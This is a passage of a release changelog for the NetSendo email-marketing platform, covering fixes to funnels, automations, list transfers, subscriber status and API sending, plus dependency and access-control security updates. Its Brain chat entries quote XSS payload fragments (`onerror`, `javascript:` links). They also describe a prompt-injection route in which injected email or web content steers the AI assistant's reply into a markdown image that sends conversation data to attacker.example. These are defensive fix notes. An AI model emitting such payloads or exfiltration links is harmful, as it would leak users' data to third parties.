  - **Fields are read as in the funnel condition *Field has value*.** The condition reads the field named in `field`: a custom field of the subscriber's account (global, of a list the subscriber is on, or one they hold a value for; their own value, else the field's default), or else a standard field — email, first name, last name, phone, gender, language, source, device, IP address, signup date and confirmation date (`Subscriber::getFieldValue()`).
  - **Values compare as in funnels** (`Subscriber::matchesFieldCondition()`, now shared by both): trimmed text, ignoring case — the email, first name, last name and phone conditions, which did work, were case-sensitive; *Field contains* with an empty value is never met (it matched everyone); `0` counts as filled in and whitespace alone as empty; a field with no value does not equal any text; a condition without a field is never met, whatever its type.
  - **Builder.** A field condition now offers a list of the standard fields and the account's custom fields (`conditionFields`, passed by `AutomationController::create()`/`edit()` from `Subscriber::conditionFields()`, which the funnel builder uses too) and a value, except for *is empty* / *is not empty*, with hints for gender, language and dates. A field saved earlier that is not on the list stays selected and is marked as such. Covered by `tests/Feature/AutomationFieldConditionTest.php`.
- **Brain chat ran HTML and `javascript:` links from a reply (stored XSS):** *Brain* rendered every message with `marked`, which has no sanitizer, straight into the page, so raw HTML in a message (`<img src=x onerror=…>`) ran and `[x](javascript:…)` links worked. Brain replies quote content nobody in the account controls — incoming emails, web research results, subscriber data — so such a reply could run script in an administrator's session. Messages now go through the same renderer as the release notes on the Updates page (`resources/js/utils/safeMarkdown.js`, shared by both): raw HTML is shown as text, links and images are kept only for `http(s)` and `mailto` (links open in a new tab), and any other link keeps just its label. Markdown formatting, line breaks, code, tables and the source links of web research look as before. Stored conversations need no migration: they are rendered safely the next time they are opened.
  - **Images in Brain messages are shown as links.** An image loads the moment the message is displayed, so a reply steered by injected content (`![](https://attacker.example/?d=…)`) could send data from the conversation to another server without anyone clicking. Brain now renders `![alt](https://…)` as a link to the image, labelled with its alt text or, without one, its address; an image used as a link's label shows its alt text. Release notes on the Updates page still show images.
- **The changelog on the Updates page showed release notes as raw Markdown:** *Settings → Updates → Changelog* kept only the lines of a release body that started with `-` or `*`, cut them to ten and printed them as plain text — `**`, backticks and `[#31](…)` stayed visible, `**Release date:**` lost one asterisk as if it were a bullet, `### Added` / `### Fixed` headings disappeared, nested points were flattened into the main list, and everything after the tenth point of a 30,000-character release was dropped without a hint.
  - **Release notes are rendered as Markdown** with `marked` (headings, bold, italics, code, links, nested lists, tables). The body comes from GitHub and is inserted as HTML, so raw HTML in it is shown as text — notes mention tags like `<select>` outside code spans — and only `http(s)` and `mailto` links and images are kept; links open in a new tab.
  - **Long notes are collapsed** to a fixed height with a *Show full release notes* / *Show less* toggle, shown only when the notes do not fit.
  - The card no longer repeats the version under its heading (release names are just `vX.Y.Z`), and the release date follows the interface language instead of always being in English.
- **Event listeners ran twice — two new-subscriber notifications per signup, double lead-scoring points:** Laravel 11+ `Application::configure()` registers the framework's own event provider, which auto-discovers every `handle*()` method with a typed event parameter in `app/Listeners`. `App\Providers\EventServiceProvider` maps the same listeners explicitly (its `shouldDiscoverEvents()` returning `false` only covers that provider), so 22 event–listener pairs were registered twice — `php artisan event:list` showed both `SendNewSubscriberNotification` and `SendNewSubscriberNotification@handle` for `SubscriberSignedUp`. Listeners taking an untyped `object $event` (`TriggerAutomationsListener`, `DispatchWebhooksListener`) were registered once.
  - **What ran twice:** on a signup the *new subscriber* notification to the list owner went out twice, and `CreateAutoresponderQueueEntries` ran twice. Its existing-entry check kept a second queue row out, but the second run reset the entry the first had just created back to planned, so a day-0 autoresponder that CRON had picked up in between could be sent again. An unsubscribe sent the confirmation email twice. `LeadScoringListener` scored every open, click, bounce, form submission, page visit, pixel product view, add-to-cart, checkout, tag change and new CRM contact twice unless the rule has a cooldown (the default is none). `CrmEventListener` sent the overdue-task notification twice and ran the `crm_deal_stage_changed` automations one extra time. `FollowUpSequenceListener` was queued twice but skips contacts already enrolled.
  - **Discovery is now off** (`->withEvents(discover: false)` in `bootstrap/app.php`), so the explicit map is the only registration. `event:list` shows each listener once, with the same listeners per event as before except `CrmAutomationListener`, which had been registered by discovery alone and is removed (next entry). Covered by `tests/Feature/EventListenerRegistrationTest.php`, which also fails when a listener added to `app/Listeners` is not registered in `EventServiceProvider`.
- **CRM automation rules ran their actions two or three times per event:** three listeners passed the same CRM events to `AutomationService::processEvent()`: `TriggerAutomationsListener` (mapped for every CRM event in `EventServiceProvider::$listen`), the queued `CrmAutomationListener`, and `CrmEventListener` for stage changes and overdue tasks. A rule on `crm_deal_stage_changed` or `crm_task_overdue` therefore ran three times per event (four before the discovery fix above), and a rule on `crm_deal_created`, `crm_deal_idle`, `crm_task_completed`, `crm_contact_created`, `crm_contact_status_changed` or `crm_score_threshold` ran twice, the second time from the queue. A *create task* action created as many tasks, a score change was applied as many times, and emails and webhooks went out as many times. `crm_deal_won` and `crm_deal_lost` ran once.
  - **`TriggerAutomationsListener` is now the only listener that runs rules for CRM events**, as it already was for every other trigger. A move into a won or lost stage fires `crm_deal_stage_changed` and then `crm_deal_won` or `crm_deal_lost` from it, in the same request instead of a queued job. `CrmAutomationListener` is removed. `CrmEventListener` keeps its log entries and the won-deal and overdue-task notifications, and no longer calls `processEvent()`. Covered by `tests/Feature/CrmAutomationTriggerCountTest.php`, which counts the triggers each CRM event fires and how many times a rule runs when a deal is won.

### Security

- **Dependencies updated to patched releases within the current major versions:** the locked packages carried published advisories, among them remote code execution in the API docs generator `dedoc/scramble` (CVE-2026-44262, critical), CRLF injection in Laravel's email rule, email header and SMTP command injection in `symfony/mime` and `symfony/mailer`, `HEAD` requests bypassing method checks in `symfony/http-kernel` / `http-foundation`, cookie and host confusion in `guzzlehttp/guzzle` / `psr7`, XSS and denial of service in `league/commonmark`, and on the frontend XSS on paste in `prosemirror-view`, plus `axios`, `lodash`, `vue-i18n`, `@tiptap/*`, `postcss` and `socket.io-parser`. Notable versions: `laravel/framework` 12.56.0 → 12.71.0, `dedoc/scramble` 0.13.17 → 0.13.53, `inertiajs/inertia-laravel` 2.0.15 → 2.0.28, `laravel/reverb` 1.9.0 → 1.12.0, `stripe/stripe-php` 19.1.0 → 19.4.2, `@tiptap/*` 3.21.0 → 3.33.0, `vue` 3.5.31 → 3.5.45, `vite` 8.0.3 → 8.3.6, `axios` 1.14.0 → 1.21.0. No major version changed. `composer audit` and `npm audit` now report no known vulnerabilities.
  - **`tiptap-extension-font-size` is removed.** It was written for Tiptap 2 and installed its own `@tiptap/core` 2.x next to Tiptap 3 (vulnerable, no fix available). The message and signature editors now use the `FontSize` extension built into `@tiptap/extension-text-style`, with the same `setFontSize` / `unsetFontSize` commands and the same `font-size` inline style, so existing content keeps its font sizes.
- **The API reference is no longer public:** the `viewApiDocs` gate returned `true` for everyone, so `/docs/api` and `/docs/api.json` on every instance described the whole API to anonymous visitors and ran the docs generator for them. Only signed-in panel users may open it now; guests get 403. The links in the help menu and on *Settings → API keys* are inside the panel and keep working. Covered by `tests/Feature/ApiDocsAccessTest.php`.

## [2.1.3] – Short Description

**Release date:** 2026-09-14

### Added

- **Subscribers can be filtered by status ([#31](https://github.com/NetSendo/NetSendo/issues/31)):** the subscriber table gained a status filter — *Active*, *Inactive*, *Bounced*, *Unsubscribed* — next to the list-type filter, so undeliverable addresses can be found and cleaned up without opening contacts one by one. The export dialog follows it: exporting "the current filter" with *Bounced* selected exports exactly the bounced contacts the table shows (`status` is accepted by `POST /subscribers/export`).
- **The MCP client is published from CI with provenance:** `@netsendo/mcp-client` was released by hand from a laptop, which since 1 May 2026 is also what n8n forbids for community nodes and what npm discourages generally — a hand-published package carries no attestation, and the release depended on one machine being logged in. `.github/workflows/publish-mcp.yml` publishes it on a `mcp-v*` tag through OIDC Trusted Publishing: no token is stored anywhere, npm exchanges the GitHub identity for a short-lived credential and attaches the provenance statement itself. The tag prefix is deliberately its own — the application's `release.yml` tags `v<version>` from the VERSION file, and neither it nor the image build reacts to tags — so the client and the platform release independently. The workflow refuses to publish when the tag and `mcp/package.json` disagree, because npm never lets a version number be reused.
- **The npm-distributed integrations report their version like the WordPress plugins do:** `plugin/heartbeat` accepted only `wordpress` and `woocommerce`, and `config/netsendo.plugins` knew only those two, so an account owner had no way of seeing which version of the n8n community node or the MCP client anybody was running — the two integrations that are updated by the customer, not by a deploy. Both are now registered in that config (with their npm page as the download URL), the heartbeat accepts any type present in the registry instead of a hard-coded pair, and the connection summary carries a counter per integration rather than two fixed ones. The n8n node (1.3.2) reports in when a trigger is activated.

### Fixed

- **Funnels stopped at the first delay or condition wait, and a condition wait failed on MySQL:** a funnel runs its steps inline at enrollment until it reaches a delay or a condition step with *Wait for condition*. Continuing from there is the job of `FunnelExecutionService::processReadyEnrollments()` (delays) and `FunnelRetryService::processWaitingEnrollments()` (condition checks, reminders, the *After exhausting attempts* action), but nothing called the first, and `funnels:process-retries`, which calls the second, was not in the schedule. An enrollment that reached a delay stayed `waiting` for good, and no step after a delay was ever run.
  - **New `funnels:process` runs both every minute** (`routes/console.php`, `withoutOverlapping`, output in `storage/logs/cron-funnels.log`). It replaces `funnels:process-retries`, which still works as an alias. Enrollments whose delay has already passed resume on the first run after the update and get their next step, usually an email, straight away; `SELECT COUNT(*) FROM funnel_subscribers WHERE status = 'waiting' AND next_action_at <= NOW()` shows how many. Enrollments of a paused funnel are not resumed until it is activated again.
  - **The `waiting_condition` status can be stored.** `FunnelExecutionService` sets it when a waiting condition is not met yet, but the `funnel_subscribers.status` enum never allowed it: MySQL in strict mode rejected the update (`1265 Data truncated for column 'status'`), so processing threw at that step. Migration `2026_09_14_140000_add_waiting_condition_to_funnel_subscribers_status.php` adds the value, at the end of the enum so MySQL changes it in place. `funnel_steps.condition_type` has allowed `task_completed` on MySQL since `2026_01_01_150002`; the migration adds it to the SQLite test schema only.
  - **A met condition runs its branch.** When the condition was met, or the reminders ran out with *Continue funnel*, `FunnelRetryService` moved the enrollment to the YES or NO step without running it, and nothing picks up an `active` enrollment, so it stayed there. That step now runs at once, like a step reached during enrollment.
  - **The last reminder gets its interval.** Once the maximum number of reminders had been sent, the *After exhausting attempts* action (continue, mark as inactive, unsubscribe from list) applied on the next check, which with this schedule means a minute after the last reminder. It now waits one reminder interval after it.
  - **A delay that ends the funnel completes the enrollment.** The enrollment stayed on the delay step, so every resume started the same delay again. It now completes once the delay has passed.
  - **No enrollment is left out of a run.** Both methods took the first 100 matching enrollments. Enrollments of paused funnels were skipped but still matched, and enrollments whose condition was not met yet stayed in the set, so behind 100 of either, nothing else was ever checked. Paused funnels are now filtered out in the query, all matching enrollments are processed in batches of 100, and an error on one enrollment is logged without ending the run. Covered by `tests/Feature/FunnelScheduledProcessingTest.php`.
- **Automation and funnel emails reached bounced, unsubscribed and inactive subscribers:** broadcasts and autoresponders go out through the CRON send gate (`CronScheduleService`), which skips all three, but three paths dispatch `SendEmailJob` directly and checked neither of a subscriber's global markers — the `status` column nor the `is_active_global` flag: the automation `send_email` action (`AutomationActionExecutor`), the funnel email step (`FunnelExecutionService`) and the funnel retry reminder (`FunnelRetryService`). So an address that had bounced, a globally unsubscribed contact, or one an admin had marked *Inactive* still received every automation and funnel email. All three now check the new `Subscriber::isDeliverable()` — `active` status with the flag on, the same rule as `display_status` — and skip the send otherwise:
  - **Automations:** the `send_email` action is skipped and logged, and its result in the rule log reads `queued: false` with the reason (e.g. `skipped: "Subscriber is bounced"`). A skipped send is not an error: the rule is still logged as successful and its other actions — tags, webhooks, CRM — run as before.
  - **Funnel email steps:** the email is skipped, the enrollment history records `email_skipped` with the reason, and the funnel moves on to the next step, as CRON does with a due autoresponder. A subscriber reactivated before a later email step (during a delay, say) gets that email.
  - **Funnel retry reminders:** the reminder is not sent, but the attempt is still counted (history `retry_skipped`), so the retry interval and the step's *retries exhausted* action apply as usual instead of the reminder being retried on every run.
  - `SendEmailJob` itself still does not check, like the CRON path: the gate applies when a send is dispatched. The `SendTestEmailCommand` test send is unchanged. Covered by `tests/Feature/NonDeliverableSubscriberSendTest.php`.
- **Funnels never got past their start step:** `FunnelExecutionService::processNextStep()` reads the enrollment's `currentStep` relation, and `FunnelSubscriber::moveToStep()` changed `current_step_id` without refreshing that relation once it was loaded. After the first move, processing therefore ran the same step again, recursively, until PHP gave up. A subscriber enrolled in a funnel (by an automation's *Start funnel* action) never reached the first email, delay or action: the enrollment was left `active` on the step after *start*, with the start step repeated many times in its history, and nothing picks up enrollments in that state. `moveToStep()` now keeps the relation in sync. Enrollments already stuck this way are not resumed. New enrollments do run, so funnels that never sent anything will now start emailing the subscribers enrolled from here on.
- **API transfers, funnel and automation moves and list deletion also turned opt-outs into active subscriptions on the target list:** the entry below fixed the bulk *Move to list* action, but every other path that moves or transfers subscribers between lists had the same flaw — it acted on memberships whatever their status, so people who had unsubscribed from the source list, bounced on it or not confirmed a double opt-in were signed up to the target list and its sequences started.
  - **`POST /api/v1/lists/{id}/members/move` and `/copy` transfer only active members of the source list.** The selection comes from `subscriber_ids`, `emails` and `filter` (which accepts `status: all`), and `ListMembershipController::transfer()` attached every contact it resolved to the target list — including non-active members and contacts not on the source list at all — while a move detached the source row whatever its status. Those contacts are now left untouched and counted in a new `not_active_on_source` field next to `transferred` and `already_on_target`, and the `message` states all three. A move detaches only an active membership, in one transaction with the target membership, and `SubscriberSignedUp` fires after it commits. **For API and MCP clients:** a transfer that names non-active members still returns `200`, now with those contacts in `not_active_on_source` instead of `transferred`.
  - **Funnel *Move to list* steps move only an active membership.** `Subscriber::moveToList()` detached the source row whatever its status; it now detaches only an active one and returns `false` without touching anything otherwise. It also checks the target list exists before detaching, so a missing target no longer drops the subscriber from the source list.
  - **Automation *Move to list* acts only on an active membership of the list the trigger came from.** `AutomationActionExecutor` did not use `moveToList()`: it set that membership to `unsubscribed` whatever it was — relabelling a bounced membership, and on a *Form submitted* trigger for a double opt-in form skipping the confirmation — then subscribed the contact to the target list. A contact not active on the trigger list is now skipped, and the rule log records `moved: false` with the reason. **Behaviour change:** a *Move to list* rule on *Subscriber unsubscribed*, on *Email bounced* once the address has been marked bounced, or on *Form submitted* for a double opt-in form no longer moves anyone, because the membership is not active when the rule runs. Rules whose trigger carries no list (e.g. *Tag added*) still add the contact to the target list.
  - **Deleting an email or SMS list with a transfer moves only its active members.** The delete dialog counts active members, but `MailingListController@destroy` and `SmsListController@destroy` transferred every row of the list. Unsubscribed, bounced and unconfirmed memberships now stay with the deleted list — it is soft-deleted, so their history is kept — and nobody is added to the target list in their place.
  - **Copying or adding to a list no longer restarts sequences for subscribers already active there.** Bulk *Copy to list* and *Add to list* and the automation *Copy to list* action fired `SubscriberSignedUp` for every subscriber; they now fire it only for a new or reactivated membership. Who can be copied or added is unchanged: these actions have no source list and add whoever is selected.
  - **Reactivating a membership that had bounced on the target list resets its `soft_bounce_count` on every path.** The new `Subscriber::activateListMembership()` is shared by `addToList()`, `moveToList()`, the bulk actions, the automation actions and the API. The API's `trigger_automations: false` path resets the count too. Otherwise the next temporary failure would mark the membership bounced again.
  - Rows already moved this way cannot be recovered by this fix. Covered by `tests/Feature/Api/ListMembershipTransferTest.php`, `tests/Feature/AutomatedListMoveTest.php`, `tests/Feature/ListDeleteTransferTest.php` and `tests/Feature/SubscriberBulkListMembershipTest.php`.
- **Moving subscribers between lists turned an unsubscribe into a new subscription:** the bulk *Move to list* action lets you pick any list as the source, independently of the current filter, and the subscriber table shows everyone who is active on *any* list — but `SubscriberController@bulkMove` detached every selected subscriber from the source list whatever their status there, then subscribed them active to the target list and fired `SubscriberSignedUp`. Moving "from list Y" someone who had unsubscribed from Y, bounced on Y or not yet confirmed a double opt-in on Y hard-deleted that `contact_list_subscriber` row — the opt-out record with its `unsubscribed_at`, the per-list bounce record with its `soft_bounce_count`, the pending signup — and started the target list's sequences for a person who had asked not to be mailed.
  - **Only active members of the source list are moved.** Anyone whose membership on the source list is `unsubscribed`, `bounced` or `pending` is skipped entirely: the row stays as it is, nothing is added to the target list and no event is fired. The flash message reports the real number moved and how many were skipped; when nobody could be moved it says so as an error instead of claiming success. The move runs in one transaction and the events fire after it commits.
  - **Moving onto a list the subscriber is already active on no longer restarts sequences.** `SubscriberSignedUp` is fired only for a new membership or a reactivated one, as the edit form and `Subscriber::addToList()` already do. Reactivating a membership that had bounced on the target list resets its `soft_bounce_count`, so the next temporary failure does not mark it bounced again.
  - **Bulk *Remove from list* removes only active memberships.** The table only lets you select active members of the filtered list, but `bulkDeleteFromList` itself detached whatever `list_id` it was given; it now removes active memberships only and reports how many it actually removed.
  - Rows already deleted this way cannot be recovered by this fix. Covered by `tests/Feature/SubscriberBulkListMembershipTest.php`.
- **Funnel *Move to list* steps moved nobody:** the funnel builder shows one list selector for *Move to list* and *Copy to list* and saves it as `action_config.list_id`, but `FunnelExecutionService::actionMoveToList()` read only `from_list_id` and `to_list_id` — keys nothing in the product writes — and did nothing unless both were set. Every move step saved in the builder was passed over without a trace (the enrollment history still logged `action_executed`), so subscribers stayed on their list and never joined the target list.
  - **The step moves subscribers off the list you choose, or off the funnel's trigger list.** The builder now shows a *From list* selector above *Target list* for *Move to list*. Left on its default, a step in a *List signup* funnel moves the subscriber off the funnel's trigger list, so move steps already saved with only a target start working without being edited. Other trigger types have no default: the builder flags a step without a source list, and such a step moves nobody. A `trigger_list_id` left behind after switching a funnel away from *List signup* is ignored, because it is not cleared and the builder no longer shows it.
  - **Only an active membership of the source list is moved,** as described in the list-transfer entry above: someone who unsubscribed from the source list, bounced on it, has not confirmed a double opt-in or is not on it keeps their record and is not signed up to the target list. A step whose source and target are the same list is skipped, so it cannot restart that list's sequences.
  - **A move that moves nobody says why.** The enrollment history records `list_moved` with the source and target list, or `list_move_skipped` with the reason (target list not found, no source list, same list, not active on the source list). The funnel continues to the next step either way.
  - **Behaviour change for existing funnels:** move steps saved in the builder, a no-op until now, start moving the subscribers who reach them in *List signup* funnels. Review those funnels before deploying if a move step was only added to try it out. Steps that store `from_list_id`/`to_list_id` keep working, under the same active-membership rule; the target is read from `list_id` first, then `to_list_id`. Covered by `tests/Feature/FunnelMoveToListTest.php`. UI strings added in Polish, English, German and Spanish.
- **Subscribers marked "Inactive" kept receiving broadcasts and autoresponders — behaviour change for existing installs:** "Inactive" — on the edit form, in the bulk *Change status* action, over the API (`status: inactive`) and in the file import — lowers only the boolean `subscribers.is_active_global`, while `subscribers.status` stays `active`. The per-minute CRON never read that flag: `CronScheduleService` skipped a queue entry only when `status` was not `active`, and recipient resolution (`Message::getUniqueRecipients`/`syncPlannedRecipients`) looks only at the list membership. Only the batch endpoints `POST /api/v1/email/batch` and `POST /api/v1/sms/batch` left such contacts out. So "Inactive" was a label: the contact went on getting every email and SMS broadcast and every autoresponder of their lists.
  - **CRON now skips them.** `processQueue` (email) and `processSmsQueue` (SMS) mark the entry of a subscriber whose flag is off as `skipped` with the reason *Subscriber is marked inactive* — once the entry is due, not before, so an autoresponder step still ahead waits for the contact to be reactivated. The wording deliberately avoids "unsubscribe": Brain's `PerformanceTracker` counts skipped entries whose reason contains it as unsubscribes. Contacts are still planned as recipients, so audience counts do not change — they show up under "skipped" instead of "sent".
  - **What changes after the update.** Every contact currently marked *Inactive* stops receiving mail at the next CRON run, including autoresponder sequences already in progress. Review them before deploying if that status was set casually: the *Inactive* status filter on the subscriber list shows exactly these contacts (or `SELECT COUNT(*) FROM subscribers WHERE status = 'active' AND is_active_global = 0 AND deleted_at IS NULL`). Setting a contact back to *Active* resumes delivery, including the remaining steps of their sequences; what came due while they were inactive is not re-sent, as with bounced and unsubscribed addresses — *Send to missed* recovers such autoresponders. `POST /api/v1/email/send` addressed to an existing inactive contact is skipped the same way, as it already was for a bounced one (the SMS endpoints send directly and are unaffected). Besides *Active* in the interface or the API, the flag is raised by confirming a double opt-in and by the resubscribe link, but not by a new single opt-in form or API signup to a list.
  - **`PUT /api/v1/subscribers/{id}` handles `status` like the interface.** It wrote the value straight into the `status` column: `active` left the flag off, so an API client could no longer bring an inactive contact back once the flag mattered, and `inactive` stored a value the *Inactive* filter never matched while the API resource still reported the contact as `active`. `active` now sets `status = active` and raises the flag, `inactive` only lowers the flag; `bounced` and `unsubscribed` are written as before. Covered by `tests/Feature/InactiveSubscriberDeliveryTest.php`.
- **`POST /api/v1/email/batch` sent to the whole list when the request narrowed it by tags, subscribers or excluded lists:** the endpoint resolves its recipients when the request comes in — globally active members of `list_id`/`contact_list_ids`, narrowed by `tag_ids` and `subscriber_ids`, minus `excluded_list_ids` — and plans one queue entry per subscriber it found, but the broadcast it creates only kept the lists: the tag and subscriber filters cannot be expressed on a message, and the exclusions were simply not stored. The per-minute CRON (`CronScheduleService::processQueue`) runs `Message::syncPlannedRecipients()` on every due broadcast, and until sending starts that sync plans every active member of the attached lists. So the first run — within a minute, or at `schedule_at` — added everyone else on the list, subscribers on the excluded lists included, and dispatched them all, while the API had answered `202` with the narrowed `queued_count` and `email.queued` had reported the same. A batch that narrows its audience with `tag_ids` or `subscriber_ids` is now marked as a snapshot (new `messages.recipients_snapshot` column, migration `2026_09_14_120000_add_recipients_snapshot_to_messages.php`): the sync never adds recipients to it, but it still drops pending ones who leave the audience before sending starts — unsubscribed from the list, or put on an excluded list — and the planned count is the planned recipients still in that audience. The lists stay attached rather than being dropped to get the same effect, because they still matter at send time: a single list scopes the unsubscribe link to that list instead of the preferences page, and its sending schedule and per-minute limit apply. `excluded_list_ids` are now stored as the message's excluded lists — the same exclusions the editor sets — so a plain list batch with exclusions keeps following its list until sending starts, like a broadcast from the editor, without planning anybody on those lists; a batch with only `list_id`/`contact_list_ids` behaves exactly as before. The endpoint also attached the list IDs exactly as sent, not the ones it had validated: an SMS list, or another account's list on the same instance, passed in `contact_list_ids` was ignored when resolving recipients, attached nonetheless, and its members were then planned by the sync and sent this email from the caller's mailbox. Only the account's own email lists are attached now, and only its own lists as exclusions. Duplicating such a batch in the editor gives a regular draft that targets its lists, since the copy has no queue entries of its own. Batches created before this change carry no flag and cannot be told apart, so one still scheduled for later widens when it comes due as before. Covered by `tests/Feature/Api/EmailBatchAudienceTest.php`.
- **Saving a subscriber deleted their unsubscribe history and per-list bounce records:** the edit form lists only the lists a subscriber is *actively* on (`SubscriberController@edit` loads memberships with pivot `status = active`), but `SubscriberController@update` compared the submitted lists against *all* of the subscriber's memberships and detached every one that was not submitted. Because the form never showed the others, it never submitted them either, so simply opening a contact and pressing *Save* — to fix a typo in a name, say — hard-deleted every `contact_list_subscriber` row whose status was `unsubscribed`, `bounced` or `pending` (double opt-in not yet confirmed). That erased the record that the person had opted out of a list (with its `unsubscribed_at`), the per-list bounce records `BounceProcessingService` writes by default (`bounce_scope = list`, including `soft_bounce_count`), and double opt-in signups still awaiting confirmation. The update now removes only the active memberships that were left unticked — the ones the form displays — and leaves every other membership untouched. Ticking a list the subscriber had left still reactivates that membership and fires `SubscriberSignedUp` for it, exactly as before. Rows already deleted this way cannot be recovered by this fix. Covered by `tests/Feature/SubscriberUpdateMembershipTest.php`.
- **A bounced subscriber was shown as "Active" and could never be reactivated ([#31](https://github.com/NetSendo/NetSendo/issues/31)):** a subscriber carries two global markers — the `status` column (`active`, `bounced`, `unsubscribed`), which `BounceProcessingService` sets and which the CRON send gate checks (`CronScheduleService` skips anyone who is not `active`), and the boolean `is_active_global`. `SubscriberController@index`, `show` and `edit` built the status from the boolean alone (`is_active_global ? 'active' : 'inactive'`), so a globally bounced address carried a green *Active* badge while every message to it was skipped as "Subscriber is no longer active". The edit form then only wrote `is_active_global`, which left `status = bounced` untouched: no action in the interface could bring the address back.
  - **The real status is shown.** New `Subscriber::display_status` returns `bounced` or `unsubscribed` when the stored status says so — that is what stops delivery, so it wins — and otherwise `active`/`inactive` from the flag. The subscriber table, the subscriber card and the edit form all use it, with the badges and translations that already existed for those values; the card's badge no longer reports every non-active contact as "Inactive".
  - **Choosing "Active" reactivates.** On the edit form and in the bulk *Change status* action, `active` now sets `status = active` as well as the flag, and zeroes the soft-bounce counters of a reactivated contact — a counter left at the list's threshold would mark the address bounced again on its next temporary failure. Re-adding a list on which the membership had bounced resets that list's counter too.
  - **Nothing clears a bounce by accident.** A bounced or unsubscribed contact opens in the edit form with that status selected and a note explaining why sends skip it; saving without changing it keeps it. `inactive` only lowers the flag and never clears the stored status, and the status cannot be set to `bounced`/`unsubscribed` by hand (the form accepts only `active`, `inactive` or the status the contact already has).
  - **The export tells the truth as well.** The `status` column of the subscriber export carried the same `active`/`inactive` mask; it now writes the display status. The importer does not read `bounced`/`unsubscribed` back, so re-importing such a file leaves those contacts exactly as they are.
  - Delivery rules are unchanged: bounced and unsubscribed addresses are still skipped by CRON until reactivated. Covered by `tests/Feature/SubscriberStatusTest.php`. UI strings added in Polish, English, German and Spanish.
- **Emails sent through `POST /api/v1/email/send` — and `/email/batch` to `subscriber_ids` or `tag_ids` — were never delivered, yet ended up marked as sent:** both endpoints create a `broadcast` with `status = scheduled` and plan one queue entry per recipient they resolved, but attach no contact list (the batch endpoint attaches one only when it targets `list_id`/`contact_list_ids`). Before dispatching anything, the per-minute CRON (`CronScheduleService::processQueue`) runs `Message::syncPlannedRecipients()` on every due broadcast, and that sync measures the planned entries against the message's audience — its contact lists and CRM contacts. A message with neither has an empty audience, so every entry was marked `skipped` ("Subscriber removed from list or unsubscribed") in the very run that was supposed to send it, the planned count dropped to 0, and the "FIX #13" auto-complete then flipped the broadcast to `sent`. No `SendEmailJob` was ever dispatched, although the API had answered `202 Email queued` and fired `email.queued` — which hit every email sent this way from the n8n node and the MCP client, and scheduled ones (`schedule_at`) as soon as they came due. The sync now leaves a broadcast with no list and no CRM contact attached alone: its recipients are exactly its queue entries, so they stay planned, the planned count is kept and CRON dispatches them. List- and CRM-based broadcasts behave as before — recipients who leave the list before sending starts are still dropped, including when the list itself has since been deleted (lists are soft-deleted, so the attachment survives and still counts as an audience). Messages already lost this way are not re-sent automatically; scheduled ones that were not due yet at deploy time go out normally. The SMS endpoints were not affected: they hand each message straight to `SendSmsJob` instead of the CRON queue. Covered by `tests/Feature/Api/EmailApiDispatchTest.php`.
- **Saving a broadcast could crash with `SQL 1062 Duplicate entry … message_queue_entries_message_id_subscriber_id_unique` ([#30](https://github.com/NetSendo/NetSendo/issues/30)):** `MessageController@update` marks a "send now" broadcast as due (`status = scheduled`, `scheduled_at = now()`) and then populates its queue through `Message::syncPlannedRecipients()`. The per-minute CRON (`CronScheduleService::processQueue`) selects exactly such messages and runs the same sync. Both read the existing entries, both computed the same "new" recipients, and each then inserted them one `create()` at a time — whichever came second hit the `(message_id, subscriber_id)` unique index and the save ended in a 500. The bigger the list, the longer that window stayed open, which is why it showed up on large, freshly duplicated broadcasts; duplicating a message was not the cause in itself, since the copy carries no queue entries. The broadcast branch now inserts in bulk with `insertOrIgnore` (chunks of 1000), so populating the queue is idempotent, a recipient already planned by a concurrent sync is simply skipped, and `added` counts only the rows this call actually inserted. It is also one query per chunk instead of one per subscriber. The same check-then-create race with CRON was closed at the other places that plan entries for a message that is already due — *Resend* (new recipients only), *Send to missed*, `POST /api/v1/email/batch` and the `CreateAutoresponderQueueEntries` signup listener (where a lost race used to fail the queued job and retry it for nothing). Covered by `tests/Feature/MessageQueueSyncTest.php`, which reproduces the interleaving deterministically.
- **The n8n trigger could not register `email.queued` — and took the whole trigger down with it:** the platform dispatches that event from `EmailController`, but it was missing from `Webhook::EVENTS`, against which `POST /api/v1/webhooks` validates. Since a trigger registers every selected event in one request, ticking "Email Queued" in n8n failed the registration of the entire node, not just that one event. Added to the catalog.
- **Campaigns activated through the API/MCP never sent anything — every recipient was reported as "skipped":** `messages.status` only ever means `draft`, `scheduled` or `sent`, but `POST /api/v1/messages/{id}/send` wrote `active` for autoresponders and `sending` for broadcasts. Nothing in the product understands those two values: both the signup listener (`CreateAutoresponderQueueEntries`) and the CRON processor (`CronScheduleService::processQueue`) select on `status = 'scheduled'`. So a queue message activated over the API was invisible to the entire send pipeline — no queue entry was created when somebody subscribed, CRON never backfilled or dispatched one, and each new subscriber rolled straight into the "skipped" counter on the message list, which reports recipients whose send time has passed with no entry behind them. The message meanwhile showed as **Active** in the interface, because that badge reads `is_active`, not the status. A broadcast sent the same way kept its planned recipients and was never dispatched at all. The endpoint now writes `scheduled` in both cases (and syncs recipients on activation, so the stats are populated immediately), and migration `2026_09_05_120000_repair_api_activated_message_statuses.php` repairs existing rows: autoresponders return to `scheduled` and resume sending, while broadcasts are deliberately **not** auto-dispatched — one could be weeks old — and go back to `draft` (or `sent` if delivery had partially happened) for the owner to decide.
- **Activating a draft queue message from the message list left it just as invisible:** the Active/Inactive toggle only flipped `is_active`, so a message saved as a draft and then switched on kept `status = 'draft'` and was skipped by the same two queries — labelled Active, sending nothing. Activating now promotes the draft to `scheduled` as well.
- **`list_mailboxes` (MCP) hid the very thing a caller picks a sender by:** the tool mapped `email` and `is_verified`, neither of which the API returns — a mailbox has `from_email`/`from_name` and there is no verification flag at all — so both came out `undefined` and were dropped from the JSON. An assistant asked to choose a sender saw only ids and display names, several of them identical, with no address behind them, while the tool's own instructions told it to prefer `is_verified: true`. It now returns `from_email`, `from_name` and `provider`, and `GET /api/v1/email/mailboxes` additionally exposes `allowed_types` — the allow-list that decides whether a mailbox will send broadcasts, autoresponders or system mail, and which silently rejects the send when it does not match.
- **A day-0 autoresponder could be missed whenever its queue entry was not created at signup:** the CRON backfill only schedules recipients whose send time is still in the future, but a day-0 message is due at the very instant somebody subscribes, so by the next CRON tick it is always slightly overdue and could never be recovered — the subscriber went straight to "missed". Entries whose send time passed within the last `EMAIL_AUTORESPONDER_BACKFILL_GRACE_MINUTES` minutes (default 60) are now backfilled. Anything older still stays "missed" for the explicit *Send to missed* action, so activating a sequence on an existing list never blasts it.

## [2.1.2] – Short Description

**Release date:** 2026-09-04

### Added

